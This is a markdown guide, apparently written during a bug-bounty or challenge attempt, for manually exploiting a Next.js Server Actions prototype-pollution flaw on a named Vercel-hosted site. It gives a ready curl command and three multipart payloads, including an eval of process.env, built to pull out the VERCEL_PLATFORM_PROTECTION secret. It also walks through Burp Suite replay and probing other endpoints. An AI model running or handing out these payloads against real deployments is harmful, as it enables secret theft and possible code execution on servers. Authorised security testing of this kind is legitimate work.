# Manual Browser Testing Guide

Since automated tools are getting responses but not extracting the secret,
let's try manual browser testing to understand what's happening.

## Step 1: Open Browser DevTools

1. Open Chrome/Firefox
2. Navigate to: https://nextjs-cve-hackerone.vercel.app
3. Press F12 to open DevTools
4. Go to Network tab
5. Clear the network log

## Step 2: Capture Legitimate Requests

1. Interact with the page (if there are any interactive elements)
2. Look for requests with these characteristics:
   - Content-Type: text/x-component
   - Content-Type: multipart/form-data
   - Headers containing "Next-Action"
   - URLs containing /_next/

3. Right-click on any POST request → Copy → Copy as cURL

## Step 3: Test with cURL

Save the copied cURL command and modify it:

```bash
# Example cURL command (modify with your captured request)
curl 'https://nextjs-cve-hackerone.vercel.app/' \
  -H 'Content-Type: multipart/form-data; boundary=----WebKitFormBoundary' \
  -H 'Next-Action: test' \
  --data-raw $'------WebKitFormBoundary\r\nContent-Disposition: form-data; name="__proto__[then]"\r\n\r\nprocess.env.VERCEL_PLATFORM_PROTECTION\r\n------WebKitFormBoundary--'
```

## Step 4: Look for Output

Check the response for:
- The secret value directly
- Error messages containing the value
- Redirect headers with the value
- Any VERCEL_ references

## Step 5: Try Console

In browser console, try:
```javascript
// If the page has any exposed Next.js internals
console.log(window.__NEXT_DATA__)
console.log(window.__next)
```

## Alternative: Use Burp Suite

1. Configure browser to use Burp proxy (127.0.0.1:8080)
2. Capture requests to the target
3. Send to Repeater
4. Modify the request body with exploit payload
5. Observe responses

## Quick Test Payloads

Try these in Burp Suite or cURL:

### Payload 1: Simple Prototype Pollution
```
------WebKitFormBoundary
Content-Disposition: form-data; name="__proto__[then]"

process.env.VERCEL_PLATFORM_PROTECTION
------WebKitFormBoundary--
```

### Payload 2: Constructor Access
```
------WebKitFormBoundary
Content-Disposition: form-data; name="__proto__[constructor][prototype][then]"

process.env.VERCEL_PLATFORM_PROTECTION
------WebKitFormBoundary--
```

### Payload 3: Direct Eval
```
------WebKitFormBoundary
Content-Disposition: form-data; name="0"

{"__proto__":{"then":"eval('process.env.VERCEL_PLATFORM_PROTECTION')"}}
------WebKitFormBoundary--
```

## What to Look For

Success indicators:
- Status 500 with error message
- Redirect header with value
- Response body containing VERCEL_PLATFORM_PROTECTION
- Any unusual response different from normal

## If Nothing Works

The application might:
1. Not have Server Actions enabled
2. Have additional protections
3. Require specific endpoint (not just /)
4. Need authentication/session

Try:
- Different endpoints: /api, /login, /dashboard
- With cookies if you can create an account
- Different HTTP methods: PUT, PATCH
